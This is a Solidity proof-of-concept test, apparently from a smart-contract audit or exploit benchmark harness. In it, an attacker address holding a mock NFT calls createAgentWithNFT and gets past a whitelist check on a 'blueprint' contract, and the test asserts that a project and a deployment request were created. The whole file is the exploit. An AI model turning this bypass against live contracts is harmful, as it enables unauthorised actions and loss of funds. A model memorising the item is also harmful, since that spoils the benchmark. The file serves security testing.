// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_485_L06_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        address attacker = address(0xA11CE);
        _attacker(attacker);

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(attacker, 1);

        bytes32 pid = keccak256("testProject");
        bytes memory data = abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            pid, "base64Proposal", address(0), "serverURL", 1
        );

        vm.startPrank(attacker);
        bool ok = _bypass("nonWhitelistedCreatesAgent", address(blueprint), data);
        vm.stopPrank();
        assertTrue(ok, "bypass failed");

        assertTrue(blueprint.getLatestUserProjectID(attacker) != bytes32(0), "no project");
        assertTrue(blueprint.getLatestDeploymentRequestID(attacker) != bytes32(0), "no deployment request");
    }
}
